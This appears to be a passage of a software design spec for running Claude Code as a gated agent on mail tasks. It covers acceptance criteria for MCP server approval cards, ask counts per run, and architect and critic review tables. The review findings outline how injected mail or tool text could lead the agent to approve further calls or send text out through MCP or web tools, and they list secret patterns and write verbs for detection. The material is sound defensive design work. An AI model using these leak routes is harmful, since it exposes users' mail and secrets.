- **AC-78 (S).** `.mcp.json` is changed after the card is shown: the run starts the command that was shown. (R-62)
- **AC-79 (S).** A changed command, argument, variable or address brings the card back for that server only; with none changed no card shows, after a yes or a no, and the start card names what starts. (R-66, R-67)
- **AC-80 (S).** Each kind of R-61, R-63 and R-64 is left out and named, `${` left after filling, `postgres://me:example@host/db`, `DB_PASSWORD=example` and an `mcp_config` path inside the project included; a server called like a mapped preset or like one of the user's own gets nothing of theirs. (R-61, R-63, R-64) The card also says that servers added to Claude Code for this project only are not used. (O-14)
- **AC-81 (S).** A tool that declares nothing, one that declares a write, one added during the run, and every tool when the status answer is missing or unreadable are refused and shown; one declared read-only shows the card on every call. (R-69 to R-71)
- **AC-82 (S).** A write verb declared read-only is refused. (R-70)
- **AC-83 (S).** No command, address or key of a server reaches a log, a trace or the store; the copy is gone once the servers have started, and after a stop or a crash. An unexpected server ends the run before any mail is written. (R-62, R-69)
- **AC-84 (contract check, before the slice is built).** **Held on Claude Code 2.1.352 on 24 December, before slice 4's runner let go; asked again in slice 4's own check.** On the real program: `mcp_status` answers before the first message, says which `source` a server of `--mcp-config` has, names each tool as a call does or in a way HyperMe can match, and tells a declared tool from an undeclared one; a relative command starts in the project's folder; removing the copy after the start breaks nothing. If the first fails, R-69 needs a new design. (R-62, R-69)
- **AC-85 (before the slice is built).** On a test copy that holds the microphone and Accessibility permissions, a program started as a run would start it has neither. If it has, this slice is blocked until a run can start without them. (section 8) **Answered 24 December: it has both, and one that is let go has neither, on a throwaway app on macOS 26.7.3. The slice waits for AC-88.**
- **AC-86 (S).** A long command, a line break, an invisible character and a false "connects to" line inside an argument all show as what they are. The card of a call names where it goes, and offers no `A` for a call to a program that holds an email address of the thread. A double Enter answers nothing. (R-65, R-71)

#### Its review (24 December 2026)

One architect and one critic pass in clean contexts (general agents following `.claude/agents/`), both FIX FIRST; every finding is answered above. The critic's return pass asked for three
more changes of text and two small ones, all taken as written: contact details on every server, what counts as a key, what "not expected" means, Enter's wait, R-5.
**Taken:** the status step before the mail; the way round through `mcp_config`; names of the run's own; double filling of variables; the private
file left out; the no is kept; the card's text on what a yes covers; nothing hidden on it; address servers; the two checks before building. **Where they disagreed:** the critic wanted
more of the project's files in the hash, the architect none; none, with the card saying so (limit 2). **Not taken:** a warning for shells and inline code,
since the list would never be whole and a command without the warning would look safe; the card shows every command whole instead.

### O-12: how often a normal run asks

**What was compared.** The rule as first built tried to tell harmless text from a path; the rule now asks every time.

| | First rule: unasked on plain words | Now: always asks |
| --- | --- | --- |
| Code of the two files that decide | 2,058 lines | 1,800 lines (1,871 with the longer list of 23 December); the 258 fewer were nearly all recognition of spellings |
| What had to be true for it to be safe | No spelling of a path passes for words. Reviews disproved it five times | You read the card |
| Still not proved | A name among several words, glued options, a path over four fields, `!(name)` | That a spelling HyperMe does not see is noticed by you on the card |
| Asks in the run below | 9 | 15 |

An invented run: the reply about the 2.3 release that breaks someone's dates, in a small library's project, with a notes
server and a code-search server. How many of each call is invented:

| What the agent does | Calls | Asks before | Asks now |
| --- | --- | --- | --- |
| Searches and reads the project with its own tools (Grep, Read) | 3 | 0 | 0 |
| Searches the web ("date parsing library 2.3 breaking change") | 1 | 0 | 0 |
| Reads mail or the tracker on a server named at setup (O-6) | any | 0 | 0 |
| Notes: searches ("release 2.3 dates"), opens one by its name | 3 | 0 | **3** |
| Code server: looks up a name (`parse_date`), lists `src` | 3 | 0 | **3** |
| Notes by path (`notes/release-2.3.md`) | 3 | 3 | **3** |
| Code server: a name in one file (`src/dates.rs`), lists two folders | 6 | 6 | **6** |

**Of the 15, five reach you and ten are refused.** Without the two servers the same run asks nothing, and the agent's own tools do all
that the code server does here, so what is lost is the notes past the fifth call. An ask whose card has no `A` (it holds
words of the mail) also uses one of the five. **And a note with a long id cannot be opened at all:** the id came from the server's own search,
so it counts as text the run has read, and the card offers no `A` (R-24). Before, a named server could be sent its own text back.

**Is five still right? Yes, for the trial.** It was set for rare asks (R-29), and with 15 it cuts the run short, but fifteen cards would
teach you to press `A` without reading, and now your reading is the check. One thing does get worse: the
agent's own questions share the five, so a chatty server can use up the question it needed to ask you.

**What the trial counts:** asks per run and per tool, how many were allowed, and how many calls the limit refused.

**If they annoy, in this order. A proposal: nothing of it is built.**

| Step | Asks in the run above | What it risks |
| --- | --- | --- |
| 1. The task's text tells the agent to use its own file tools first | Unknown until tried; at best the 6 of the notes server | Nothing |
| 2. **One ask covers one tool on one named folder, for that run** | 8: one for each tool and folder (`notes`, `src`, `src`), and the 5 calls that name no folder | The tool may show a secret file below that folder that no argument names |
| 3. Exact rules for one server that matters, as your mail and tracker have | 0 for that server | A rule written wrong; it gets the same reviews |
| Any time: the agent's questions get a count of their own | The same | Up to five more cards |
| Any time: `A` is offered for text the same server returned | The same, but notes with long ids open | Little: the text goes back where it came from |

Step 2 needs, so as not to reopen what the reviews closed: only one spelling counts (one argument is a whole path from `/`, every
other is empty or a number); it is looked up again on every call, links followed; and the card names the tool and the folder,
has a key of its own beside `A`, and does not offer it for the project's own folder, for one that holds a secret file, or
when `A` is not offered.

**Terms, in one sentence, read and acknowledged with the approval:** starting your own, unmodified Claude Code on your own
login reads as fitting Anthropic's terms, but no page says so outright, and that risk is yours.

### What Hyper knows, in a deep task (for 0.6)

The owner's answers of 24 December 2026, by button, relayed by the coordinator. They arrive with the knowledge base; nothing
of slices 1 to 8 changes, and nothing of it is built here.

- **K-4, a reply to someone** ("No (Recomendado)"): of what Hyper knows, it carries only what was already shared with
  that person, as a quick draft does.
- **K-5, a task for himself** ("Sí, solo ese proyecto (Recomendado)"): it may carry what Hyper knows of that one project. The
  list is shown before the task starts, and one key takes all of it out.
- **K-7, the conversation Claude Code keeps** ("Solo si lo pido (Recomendado)"): a task for himself that carried what Hyper knows keeps
  its conversation only if he chose so at the start. Replies keep theirs, as decided on 2 December.
- **K-6, not settled:** whether a task that carries what Hyper knows may also search the web. He said that Hyper looks things up on
  the web and never sends data to it, which does not answer this. **Our default until he answers, not his decision:** the two
  stay apart, so such a task has no web.

## 13. Non-goals

Codex (a later spike, before which the owner decides on its shell reads, section 5); call summaries and deep answers in Chat; Settings → Tasks and Projects; cue
words and "with <model>"; a Deep task button on mail rows; choosing the project from the mail (#625); running the contract check from the
app; remembering an allowed tool beyond one call; opening a kept run with ⌘O
(A-10 checks it by hand); background, scheduled or batch runs; any write by the agent, even one the
user would allow; the provider layer of spec 560; HyperMe indexing or reading project folders.

## 14. Design review

### Round 1 (on the first plan)

An architect pass and a critic pass, each in a clean context, on the first plan (6 December 2026). Both answered REVISE. Every finding is taken; where it changed the plan:

| # | Pass | Finding (short) | Answer |
| --- | --- | --- | --- |
| 1 | Architect, high | No module boundary for the runner | Three layers, section 3 |
| 2 | Architect, high | Standard input closed after one write blocks 0.4's handler | Kept open with stream-json; event receiver and control sender; route (a) or (b) left to 0.4 with the MCP-server conflict noted, sections 3 and 5 |
| 3 | Architect, high | The child inherits HyperMe's environment and `PATH` | Cleared environment, binary from config or known folders; AC-4, AC-5 |
| 4 | Architect, medium | Tool lists invented when presets hold them | Allow and deny lists from the presets, plus the owner's exact names; section 3, AC-7 |
| 5 | Architect, medium | A-2 failing leaves one refusal layer | Exact names from `system/init`; unlisted servers refused; section 4 gate |
| 6 | Architect, medium | Re-calling the read helpers duplicates `draft::prepare` | `read_for_reply` extracted and shared, section 3 |
| 7 | Architect, medium | Process lifecycle gaps | `libc` named; standard error drained, mapped, dropped; guard; crash note; feature name checked; section 3, AC-15, AC-17 |
| 8 | Architect, low | Managed settings; connector prefix may not load | A-12; connector case recorded as unverified if so |
| 9 | Architect, low | AC-3 too narrow | Words, style and name included; arguments listed, AC-3 |
| 10 | Architect, low | Marker test must cover stream events | AC-19 |
| 11 | Critic, high | The gate is too weak | A-3, A-4, A-5, A-8, A-11, A-13 in the gate, section 4 |
| 12 | Critic, high | The owner's real servers are never checked | Part B0, AC-21 |
| 13 | Critic, high | The allow list is undefined | Section 3; "a tool of his own setup used" recorded per run |
| 14 | Critic, high | The accepted mitigation (web lines, Refused) untested | AC-12, AC-13 |
| 15 | Critic, high | No injection test, no stop rule | A-11; stop-the-day rules, section 5 |
| 16 | Critic, medium | Questions off without quoting the owner; AskUserQuestion under `dontAsk` unknown | Owner question 2 quotes him; A-13; the count that decides the question card |
| 17 | Critic, medium | No decision rule | Written before the day, owner question 5 |
| 18 | Critic, medium | Plan-window use, budget meaning, first-step time unmeasured; "$1.00" misleads on a plan | Recorded before and after; A-14; A-9; start card says "counts against your Claude plan" |
| 19 | Critic, medium | ACs bundle behaviours; missing ACs | Split into AC-6 to AC-8, AC-9 to AC-11; AC-5, AC-15, AC-18 added |
| 20 | Critic, medium | Terms missing | Terms paragraph, section 5 |
| 21 | Critic, low | Kept threads leave mail on disk | Privacy paragraph; owner question 4 |
| 22 | Critic, low | The trial cannot decide Codex | Said in sections 1 and 8 |

Section and AC numbers in this table refer to the first plan; this spec renumbers them. Row 16's "count that decides the question card" no longer applies: the card is in the trial (round 2).

### Round 2 (on the plan with the question card)

An architect pass and a critic pass, each in a clean context, 6 December 2026. Both answered
REVISE; the architect marked findings 1 to 3 as blocking the card. Every finding is taken:

| # | Pass | Finding (short) | Answer |
| --- | --- | --- | --- |
| 1 | Architect, high | Allow during a run amends research sections 3 and 4.6; name heuristics cannot see a write in the arguments; cut arguments hide it | Recorded as Q-1b for the owner's own words, with refusing recommended; full arguments before A (R-24, AC-28); words from the mail block A (AC-29) |
| 2 | Architect, high | ⌘↵ for the rest of the run lets later injected calls through | Dropped: an allow is one call (R-18, R-24, AC-27) |
| 3 | Architect, high | Esc without an answer hangs the control request | Every ask gets exactly one answer (R-22, AC-18) |
| 4 | Architect, medium | The policy is spread; argv and run time can drift; unknowns should fail closed | One pure `decide`, argv from its table (R-13, AC-14); fail closed (section 7) |
| 5 | Architect, medium | Route (b) is undocumented; (a) is less of a conflict than said; no request id | Q-2 with (a) recommended; golden fixtures for (b); `respond(request_id, …)` (R-21, section 7) |
| 6 | Architect, medium | Paused limits let an injected run loop asks without bound | Ask cap and hard limit (R-29, R-30, AC-36, AC-38) |
| 7 | Architect, medium | Most of the card's plumbing exists (`within`, `Pending`, `ApprovalAsk`) | Reused, section 5 table |
| 8 | Architect, medium | B-1 with prompts to the host but no handler would hang | B-1's reader refuses every ask (section 11) |
| 9 | Architect, low | AskUserQuestion carries up to 4 questions and multi-select; digit keys need focus | R-23, AC-21, AC-22; R-27, AC-34 |
| 10 | Critic, high | "Does not look like a write" is not safe; missing verbs; navigate and run tools | "HyperMe can't tell" copy, A not Enter, more verbs, shell, terminal, browser patterns (R-15, R-16, R-24, AC-15, AC-26) |
| 11 | Critic, high | Allow reverses research section 3; owner's own words needed | Q-1b, refusing recommended |
| 12 | Critic, high | ⌘↵ unchecked; Claude Code could save permissions | ⌘↵ dropped; no permission updates and settings unchanged (R-18, AC-30) |
| 13 | Critic, high | Unanswered asks hang; unbounded asks; answers not tied to requests; a key landing on the next card | R-22, R-29, R-30, request ids (R-21), 500 ms guard (R-27, AC-33) |
| 14 | Critic, medium | No `PATH`, so `npx` and `uvx` servers fail and DD-3 goes untested | Fixed `PATH` (R-10); B0 lists failed servers |
| 15 | Critic, medium | Missing ACs: several questions, multi-select, no options, malformed, away, exit, cancel, caps, guard | AC-18 to AC-23, AC-33, AC-36, AC-38, AC-39 |
| 16 | Critic, medium | Bundled ACs; AC-28 should be a table | Split throughout; AC-15 is a table test |
| 17 | Critic, medium | "Half" undefined; stopped runs; card waits distort time; no rule for the card | R-40 with its denominator, time with and without waits, the card rule |
| 18 | Critic, low | Leftover text (0.4 adds the card; A-1 to A-14; route note; round 1 row 16) | Rewritten as this spec |
| 19 | Critic, low | Card timings, refusal on timeout, paused limit, keys and copy chosen silently | Q-3 and Q-4 |

The General Coordinator's build-path check (6 December 2026) passed the spec and asked for:
Q-0 and own projects only (R-2a, an invented personal example in section 1); Q-1 split, with
recommendations for every question and the terms sentence (section 12); web calls through
`decide` (R-14a, AC-50a to AC-50c, A-19); symbolic links (R-17, AC-50d, A-18 in the gate); more
secret patterns and a project's own (R-15, AC-50e); a token for route (a)'s connection (since rejected with route (a); appendix);
budgets (R-41, R-42, AC-51a); and ending a leftover run after a crash (R-43, AC-50f). All done.

Added after round 2 at the coordinators' request: the card builds on #561's (section 5), which
lands first, with two reviews for key-taking code; deep runs stay off spec 560's provider layer
(R-3); the security review and red-team pass (section 6); the pre-mortem (section 10); the docs
check of section 5, which dropped A-7 (no server hints in asks) and made the ask route Q-2.

### Round 3 (on the refresh of 22 December 2026)

An architect pass and a critic pass, each in a clean context (general agents told to follow `.claude/agents/`),
on the refreshed spec and slices. The architect answered CHANGE FIRST, the critic FIX FIRST. Every finding is
taken except where the answer says so. A = architect, C = critic.

| Finding (short) | Answer |
| --- | --- |
| A1, C1: a mail's `@file` is read, and `/command` run, with no tool call | Confirmed by P-7; R-7a, AC-67 |
| A2, C7: the probes ran with an environment a real run would not have; a version number of the policy is forgotten | R-10's two switches, one function for both; a fingerprint; section 6 says what stays uncheckable |
| A3, C5: an allowed MCP read, or a web tool that is an MCP tool, carries text out | R-14c, AC-69, O-6; no `A` on a key or read text (R-24) |
| A4a, C2: no rule for Claude Code's own tools | R-13c |
| A4b, C3: the write verbs refuse the presets' reads | An order of rules, the presets' reads first; R-16, R-17a, AC-72 |
| A5, C3: which server is which preset is unknown | The project says it (R-14). C3 asked to match by address: not taken, HyperMe does not open that file (R-9a) |
| A6, C12: `A` could be typed into another app, or land on the next card | R-27a, AC-33, AC-75, O-7 |
| A7, C6: the start check came after the mail was given, and its words were false | Two steps, R-12a, AC-56 |
| A8: the adapter's shape would be rewritten for Codex | Section 7, `open`, `on_line`, `answer` |
| A9: one call reaches `decide` twice | R-13a, AC-74 |
| A10, C4: the web check misses failed outputs, his own words and answers | The stream's results, everything sent, and no web call with a result missing; R-14a, AC-68. C4 also asked for the project's `CLAUDE.md`: not taken, DD-7; section 6 says it |
| A11: "the secret scan's patterns" are not in the program | A short list in the core, R-14a; out of R-15 |
| A12, C9: file names ignore case; searches are best-effort; two names missing | R-15, R-13d, AC-71, P-8 |
| A13: a leftover run is only partly found | Start time in the record, R-43; servers proved to end by themselves |
| A14: small wrong claims | "No new crate", the config's missing keys, "version range", the fake-agent sentence: corrected |
| A15: the contract check must be a library function, with no bypass | tasks.md, slice 4 |
| A16: slice 5 is too large | Split in two |
| A17: order against spec 1192 | After its slices 1 to 4; card serial and `Motion` named in tasks.md |
| A18, C8: rows missing; claims past the evidence | P-8 run; the rest named in section 8; O-1 reworded |
| C10: refusals by Claude Code itself never reach the screen | R-19, AC-54 |
| C11: a withdrawn ask leaves a live card | R-21a, AC-70 |
| C13: criteria in slices that cannot prove them | tasks.md; AC-73 added |
| C14: machine checks missing under rule 976 | Named in tasks.md |
| C, follow-ups: numeric and IPv6 addresses; logs outside the project; a smaller MCP file | Slice 1's test rows; A-8; the config's comment and O-1 |

The critic's return pass on these answers (same day) found four openings in them, all closed: matching verbs as
whole words had made R-16 weaker than the approved text (back to anywhere in the name); a yes to O-6 could have
reached a web search tool (preset reads on a mapped server only); one click could have armed the next card (a
click each); and "came from R-9a's files" had no test (`source`). Its smaller points are in R-12, R-13a, R-13d,
R-16 and R-43. It agreed that the two findings not taken do not reopen the costly failure. A fresh critic then
read only those four fixes. The click and the `source` test hold. It answered FIX FIRST on wording in the other
two, all taken: listed tools also keep R-14b; the exception for a server's own text is written down, so R-14c and
AC-69 agree; and `unlisted = "off"` has its place in the order (R-17a), so a Linear write no list names is refused
and not offered with `A`. Checking that against the 76 Linear tools recorded in this repository showed two writes
with no verb of ours, so `mark` and `resolve` joined R-16. Slices 1 and 2 each get two security reviews.

## Appendix: rejected

- **Route (a), a helper process for asks** (rejected by the owner's answer to Q-2, 6 December
  2026). A HyperMe subcommand, started by the agent for the run as a stdio MCP server behind
  `--permission-prompt-tool mcp__<server>__<tool>`, would have passed each ask to the app over a
  Unix socket opened for that run only (a random name in a folder only the user can read, a
  per-run token handed over in a mode-0600 MCP config file and never on the command line, one
  connection, other users refused, closed at the run's end). Rejected because route (b) is the
  established pattern (section 5), needs no extra process or socket, and carries questions, which
  this route might not.
